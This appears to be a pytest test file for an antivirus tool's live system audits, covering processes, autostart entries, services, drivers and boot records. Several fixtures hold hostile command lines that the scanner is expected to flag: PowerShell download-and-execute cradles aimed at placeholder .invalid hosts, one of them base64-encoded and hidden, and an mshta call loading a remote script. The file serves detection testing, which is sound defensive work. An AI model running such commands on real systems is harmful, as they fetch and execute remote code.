"""系统检查项目（进程 / 启动项 / 服务与驱动 / 引导区）实时巡检回归。"""
from __future__ import annotations

import base64
import time
from pathlib import Path

import pytest

from dreamav.scan import live_scan, process_audit
from dreamav.scan.verdict import ScanResult, Verdict


def _row(kind: str, name: str, severity: str, issues: list[str],
         reasons: list[str] | None = None, **extra) -> dict:
    row = {
        "kind": kind,
        "name": name,
        "severity": severity,
        "issues": issues,
        "reasons": reasons or [name],
        "score": {"critical": 90, "high": 80, "medium": 55}.get(severity, 20),
        "risky": severity in ("critical", "high", "medium"),
    }
    row.update(extra)
    return row


def _report(total: int, rows: list[dict] | None = None, *, invalid: int = 0,
            ok: bool = True) -> dict:
    rows = rows or []
    return {
        "ok": ok,
        "total": total,
        "items": rows,
        "risky_count": sum(1 for row in rows
                           if row.get("severity") in ("critical", "high", "medium")),
        "invalid_count": invalid,
        "by_severity": {},
    }


def test_process_analyze_masquerade_and_legit(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("TEMP", str(tmp_path))
    monkeypatch.setenv("TMP", str(tmp_path))
    staged = tmp_path / "svchost.exe"
    row = process_audit.analyze_process({
        "pid": 4242,
        "name": "svchost.exe",
        "exe": str(staged),
        "cmdline": [],
    })
    assert row is not None
    assert row["severity"] == "high"
    assert "system_name_masquerade" in row["issues"]

    system_root = Path(monkeypatch.setenv("SystemRoot", r"C:\Windows") or r"C:\Windows")
    legit = process_audit.analyze_process({
        "pid": 888,
        "name": "svchost.exe",
        "exe": str(system_root / "System32" / "svchost.exe"),
        "cmdline": ["svchost.exe", "-k", "netsvcs"],
    })
    assert legit is None


def test_process_analyze_powershell_encoded_and_plain() -> None:
    suspicious_script = "IEX (New-Object Net.WebClient).DownloadString('http://example.invalid/a.ps1')"
    encoded = base64.b64encode(suspicious_script.encode("utf-16-le")).decode("ascii")
    row = process_audit.analyze_process({
        "pid": 100,
        "name": "powershell.exe",
        "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "cmdline": ["powershell.exe", "-NoProfile", "-EncodedCommand", encoded],
    })
    assert row is not None
    assert row["severity"] == "high"
    assert "suspicious_powershell_encoded" in row["issues"]

    benign_encoded = base64.b64encode("Get-Date".encode("utf-16-le")).decode("ascii")
    assert process_audit.analyze_process({
        "pid": 101,
        "name": "powershell.exe",
        "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "cmdline": ["powershell.exe", "-NoProfile", "-EncodedCommand", benign_encoded],
    }) is None

    plain = process_audit.analyze_process({
        "pid": 102,
        "name": "powershell.exe",
        "exe": r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe",
        "cmdline": ["powershell.exe", "-WindowStyle", "Hidden", "-Command",
                    "IEX (New-Object Net.WebClient).DownloadString('http://x.invalid/a')"],
    })
    assert plain is not None and plain["severity"] == "high"


def test_process_analyze_script_hosts_and_staging(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setenv("TEMP", str(tmp_path))
    monkeypatch.setenv("TMP", str(tmp_path))
    mshta = process_audit.analyze_process({
        "pid": 200,
        "name": "mshta.exe",
        "exe": r"C:\Windows\System32\mshta.exe",
        "cmdline": ["mshta.exe", "https://example.invalid/a.hta"],
    })
    assert mshta is not None and "mshta_remote_script" in mshta["issues"]

    script = tmp_path / "run.vbs"
    wscript = process_audit.analyze_process({
        "pid": 201,
        "name": "wscript.exe",
        "exe": r"C:\Windows\System32\wscript.exe",
        "cmdline": ["wscript.exe", "//B", str(script)],
    })
    assert wscript is not None and "script_host_staging_script" in wscript["issues"]

    benign = process_audit.analyze_process({
        "pid": 202,
        "name": "wscript.exe",
        "exe": r"C:\Windows\System32\wscript.exe",
        "cmdline": ["wscript.exe", r"C:\Program Files\App\update.vbs"],
    })
    assert benign is None


def test_audit_processes_maps_high_memory_only() -> None:
    memory_result = {
        "ok": True,
        "scanned_processes": 9,
        "denied": 2,
        "skipped_reserved": 1,
        "finding_count": 2,
        "findings": [
            {"pid": 42, "name": "demo.exe", "path": r"C:\demo.exe",
             "address": 0x1000, "size": 0x3000, "protection": "RWX",
             "signature": "MZ/PE in private executable memory",
             "confidence": "high", "note": "PE header in private executable memory"},
            {"pid": 43, "name": "jit.exe", "path": r"C:\jit.exe",
             "address": 0x2000, "size": 0x1000, "protection": "RWX",
             "signature": "NOP sled", "confidence": "low", "note": "jit noise"},
        ],
    }
    report = process_audit.audit_processes(
        records=[{"pid": 7, "name": "notepad.exe", "exe": r"C:\Windows\System32\notepad.exe",
                  "cmdline": ["notepad.exe"]}],
        memory_result=memory_result,
    )
    assert report["ok"] is True
    assert report["total"] == 1
    assert report["risky_count"] == 1
    assert len(report["items"]) == 1
    row = report["items"][0]
    assert row["kind"] == "memory_injection"
    assert "injected_pe_private_memory" in row["issues"]
    assert row["severity"] == "high"
    assert report["memory"]["low_confidence"] == 1
    assert report["memory"]["high_confidence"] == 1


def test_should_promote_row_policy(tmp_path: Path) -> None:
    def trusted(path: str) -> bool:
        return "signed" in path.lower()

    signed_exe = tmp_path / "signed.exe"
    signed_exe.write_bytes(b"MZ")
    signed_sys = tmp_path / "signed.sys"
    signed_sys.write_bytes(b"MZ")
    unsigned_exe = tmp_path / "evil.exe"
    unsigned_exe.write_bytes(b"MZ")
    unsigned_sys = tmp_path / "evil.sys"
    unsigned_sys.write_bytes(b"MZ")

    # 服务：相对路径/可疑命令告警；已签名用户目录服务与失效残留只提示。
    assert live_scan.should_promote_row("services", "service_audit", _row(
        "service", "Evil", "high", ["relative_path", "suspicious_command"],
        target="cmd.exe", target_missing=True))
    assert not live_scan.should_promote_row("services", "service_audit", _row(
        "service", "SignedApp", "critical", ["user_writable_path"],
        target=str(signed_exe), exists=True), trusted_checker=trusted)
    assert live_scan.should_promote_row("services", "service_audit", _row(
        "service", "UnsignedApp", "critical", ["user_writable_path"],
        target=str(unsigned_exe), exists=True), trusted_checker=trusted)
    assert not live_scan.should_promote_row("services", "service_audit", _row(
        "service", "Missing", "critical", ["user_writable_path"],
        target=str(tmp_path / "missing.exe"), exists=False), trusted_checker=trusted)
    assert not live_scan.should_promote_row("services", "service_audit", _row(
        "service", "Unquoted", "high", ["unquoted_service_path"],
        target=str(unsigned_exe), exists=True), trusted_checker=trusted)
    assert not live_scan.should_promote_row("services", "driver_guard", _row(
        "driver", "SignedTemp", "critical", ["driver_temp_image"],
        target=str(signed_sys), exists=True), trusted_checker=trusted)
    assert live_scan.should_promote_row("services", "driver_guard", _row(
        "driver", "BadTemp", "critical", ["driver_temp_image"],
        target=str(unsigned_sys), exists=True), trusted_checker=trusted)

    # 启动项：高风险脚本宿主告警，medium 任务用户目录只提示，已签名任务降级。
    assert live_scan.should_promote_row("autostart", "startup_items", _row(
        "run_key", "HiddenVbs", "high", ["suspicious_startup_script_host"]))
    assert not live_scan.should_promote_row("autostart", "startup_items", _row(
        "run_key", "Medium", "medium", ["user_writable_path"]))
    assert not live_scan.should_promote_row("autostart", "scheduled_tasks", _row(
        "task", "Updater", "high", ["user_writable_path"],
        target=str(signed_exe), exists=True),
        trusted_checker=trusted)

    # 进程：仅 high/critical 进入告警，medium 下载器只提示。
    assert live_scan.should_promote_row("processes", "process_audit", _row(
        "process_behavior", "powershell.exe", "high", ["suspicious_powershell_encoded"]))
    assert not live_scan.should_promote_row("processes", "process_audit", _row(
        "process_behavior", "certutil.exe", "medium", ["remote_file_downloader"]))


def test_run_live_audits_autostart_summary_and_results(monkeypatch: pytest.MonkeyPatch) -> None:
    def fake_startup(**kwargs):
        return _report(25, [
            _row("run_key", "HiddenVbs", "high", ["suspicious_startup_script_host"],
                 ["hidden vbs in AppData"]),
            _row("run_key", "MediumScript", "medium", ["user_writable_path"]),
        ], invalid=1)

    def fake_tasks(**kwargs):
        return _report(311, [
            _row("task", "Updater", "medium", ["user_writable_path"]),
        ], invalid=6)

    def fake_hijack(**kwargs):
        return _report(2, [])

    def fake_injection(**kwargs):
        return _report(37, [])

    def fake_wmi(**kwargs):
        return _report(3, [])

    def fake_bits(**kwargs):
        return _report(0, [])

    monkeypatch.setattr(live_scan.startup_risk_guard, "audit_startup_items", fake_startup)
    monkeypatch.setattr(live_scan.task_audit, "audit_tasks", fake_tasks)
    monkeypatch.setattr(live_scan.startup_hijack, "audit_hijacks", fake_hijack)
    monkeypatch.setattr(live_scan.injection_guard, "audit_injection_settings", fake_injection)
    monkeypatch.setattr(live_scan.wmi_guard, "audit_wmi_subscriptions", fake_wmi)
    monkeypatch.setattr(live_scan.bits_guard, "audit_bits_jobs", fake_bits)

    report = live_scan.run_live_audits(["autostart"], deep=False, limit=50)
    summary = report["categories"]["autostart"]
    assert summary["scanned"] == 25 + 311 + 2 + 37 + 3 + 0
    assert summary["threats"] == 1
    assert summary["advisory"] == 2
    assert summary["invalid"] == 7
    assert len(report["results"]) == 1
    result = report["results"][0]
    assert result.verdict is Verdict.SUSPICIOUS
    assert result.detection == "StartupGuard!suspicious_startup_script_host"
    assert result.path.startswith("startup://")
    assert result.factors["category"] == "autostart"
    assert "HiddenVbs" in result.reasons[0] or result.reasons
    assert summary["audits"]["startup_items"]["promoted"] == 1
    assert summary["audits"]["scheduled_tasks"]["advisory"] == 1
    assert "风险 1" in summary["note"] and "提示 2" in summary["note"]


def test_run_live_audits_services_dedupe_signed_and_relative(
    monkeypatch: pytest.MonkeyPatch, tmp_path: Path,
) -> None:
    signed_exe = tmp_path / "signed.exe"
    signed_exe.write_bytes(b"MZ")
    signed_sys = tmp_path / "signed.sys"
    signed_sys.write_bytes(b"MZ")
    service_rows = [
        _row("service", "EvilService", "high", ["relative_path", "suspicious_command"],
             ["command uses relative path"], target="cmd.exe", target_missing=True),
        _row("service", "SignedApp", "critical", ["user_writable_path"],
             ["installed under AppData"], target=str(signed_exe),
             exists=True),
    ]
    driver_rows = [
        _row("driver", "SignedApp", "critical", ["driver_temp_image"],
             ["driver in temp"], target=str(signed_sys),
             exists=True),
    ]
    monkeypatch.setattr(live_scan.service_audit, "audit_services", lambda **kw: _report(876, service_rows, invalid=4))
    monkeypatch.setattr(live_scan.driver_guard, "audit_driver_services", lambda **kw: _report(505, driver_rows))

    report = live_scan.run_live_audits(
        ["services"], deep=False, limit=50,
        trusted_checker=lambda path: "signed" in path.lower())
    summary = report["categories"]["services"]
    assert summary["scanned"] == 876 + 505
    assert summary["threats"] == 1
    assert summary["advisory"] == 1
    assert summary["invalid"] == 4
    assert len(report["results"]) == 1
    result = report["results"][0]
    assert result.path == "service://EvilService"
    assert result.detection == "ServiceGuard!relative_path"
    assert "relative path" in result.reasons[0].lower()


def test_run_live_audits_processes_only_high_and_notes(monkeypatch: pytest.MonkeyPatch) -> None:
    fake_report = {
        "ok": True, "total": 5, "invalid_count": 0,
        "note": "只读进程巡检说明",
        "memory": {"scanned_processes": 5, "denied": 1, "low_confidence": 3},
        "items": [
            _row("memory_injection", "demo.exe", "high", ["injected_pe_private_memory"],
                 ["private executable PE"], pid=42),
            _row("process_behavior", "certutil.exe", "medium", ["remote_file_downloader"],
                 ["download flag"], pid=43),
        ],
        "risky_count": 2,
    }
    monkeypatch.setattr(live_scan.process_audit, "audit_processes",
                        lambda **kw: fake_report)
    report = live_scan.run_live_audits(["processes"], deep=False, limit=50)
    summary = report["categories"]["processes"]
    assert summary["scanned"] == 5
    assert summary["threats"] == 1
    assert summary["advisory"] == 1
    assert len(report["results"]) == 1
    assert report["results"][0].path.startswith("process://42/")
    assert "只读进程巡检说明" in summary["note"]
    assert summary["memory"]["low_confidence"] == 3


def test_run_live_audits_boot_mapping(monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.setattr(live_scan.boot_guard, "audit_boot", lambda **kw: {
        "ok": True, "total": 7, "risky_count": 2, "engine": "fake-boot",
        "baseline": {"status": "ok"},
        "items": [
            _row("boot", "MBR", "high", ["mbr_changed"], ["MBR changed"], uri="boot://mbr"),
            _row("nvram", "TestSigning", "low", ["testsigning"], ["info"], uri="boot://nvram/testsigning"),
        ],
    })
    report = live_scan.run_live_audits(["boot"], deep=False, limit=50)
    summary = report["categories"]["boot"]
    assert summary["scanned"] == 7
    assert summary["threats"] == 2
    assert len(report["results"]) == 1
    result = report["results"][0]
    assert result.path == "boot://mbr"
    assert result.verdict is Verdict.SUSPICIOUS
    assert result.detection == "BootGuard!mbr_changed"
    assert "fake-boot" in summary["note"]


class FakeEngine:
    def __init__(self, *args, **kwargs):
        self.enzyme = None

    def describe(self) -> dict:
        return {"engines": [], "engine_selection": {}, "engine_summary": ""}

    def walk(self, root, recursive: bool | None = None):
        base = Path(root)
        if base.is_file():
            yield base
            return
        for path in sorted(base.iterdir()):
            if path.is_file():
                yield path
            elif recursive and path.is_dir():
                yield from self.walk(path, recursive=True)

    def scan_file(self, path, source=None) -> ScanResult:
        p = Path(path)
        return ScanResult(path=str(p), sha256="b" * 64, size=p.stat().st_size,
                          verdict=Verdict.CLEAN, score=0.01, reasons=["fake engine"])


def _wait_done(api, timeout: float = 15.0) -> None:
    deadline = time.time() + timeout
    while time.time() < deadline:
        if not api._progress.get("running") and api._thread is not None:
            api._thread.join(timeout=2)
            return
        time.sleep(0.02)
    raise AssertionError(f"扫描未在 {timeout}s 内结束: {api._progress}")


def test_gui_scan_categories_merge_live_audit(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch,
) -> None:
    import dreamav.gui_web.api as api_mod
    import dreamav.scan.categories as cats

    sample = tmp_path / "sample.exe"
    sample.write_bytes(b"MZ" + b"\x00" * 16)
    monkeypatch.setattr(cats, "category_meta", lambda: [
        {"id": "processes", "label": "系统进程", "desc": "进程巡检", "available": True},
    ])
    monkeypatch.setattr(cats, "resolve", lambda category_id, *, force=False: {
        "ok": True, "id": "processes", "label": "系统进程", "available": True,
        "paths": [str(sample)], "count": 1, "note": "进程镜像与模块",
    })
    calls: list[list[str]] = []

    def fake_live(category_ids, *, deep=False, limit=500):
        calls.append(list(category_ids))
        return {
            "ok": True,
            "categories": {
                "processes": {
                    "id": "processes", "scanned": 12, "threats": 1,
                    "advisory": 2, "invalid": 0,
                    "note": "进程巡检完成：命中高危线索 1 条，提示 2 条。",
                    "audits": {},
                },
            },
            "results": [ScanResult(
                path="process://123/demo.exe/behavior/0", sha256="", size=0,
                verdict=Verdict.SUSPICIOUS, score=0.78,
                reasons=["私有可执行内存发现 MZ/PE 头"],
                detection="ProcessGuard!injected_pe_private_memory",
            )],
        }

    monkeypatch.setattr(live_scan, "run_live_audits", fake_live)
    instance = api_mod.WebApi()
    monkeypatch.setattr(api_mod, "_new_scan_engine", lambda *a, **k: FakeEngine())
    monkeypatch.setattr(instance, "_open_scan_log", lambda: (None, None))
    monkeypatch.setattr(instance, "_record_scan_history", lambda *a, **k: None)
    submitted: list[str] = []
    monkeypatch.setattr(instance, "_auto_submit_path", lambda *a, **k: submitted.append(str(a[0])))

    started = instance.start_scan({
        "mode": "custom",
        "targets": [],
        "categories": ["processes"],
        "options": {"profile": "ultra", "engines": ["tree"]},
    })
    assert started["ok"] is True, started
    _wait_done(instance)
    assert calls == [["processes"]]
    progress = instance.poll_events()["progress"]
    items = {item["id"]: item for item in progress["items"]}
    item = items["processes"]
    assert item["status"] == "threat"
    assert item["scanned"] == 1 + 12
    assert item["threats"] == 1
    assert "进程巡检完成" in item["note"]
    assert submitted == []
    assert any(r.path.startswith("process://") for r in instance._results)
    # done categories 同步 live 统计，文件扫描计数不丢
    assert instance._scan_categories[-1]["live_scanned"] == 12
    assert instance._scan_categories[-1]["live_threats"] == 1


def test_cli_scan_category_option_registered() -> None:
    from dreamav.cli.__main__ import build_parser

    parser = build_parser()
    args = parser.parse_args(["scan", "--category", "processes,autostart", "--category", "boot"])
    assert args.category == ["processes,autostart", "boot"]
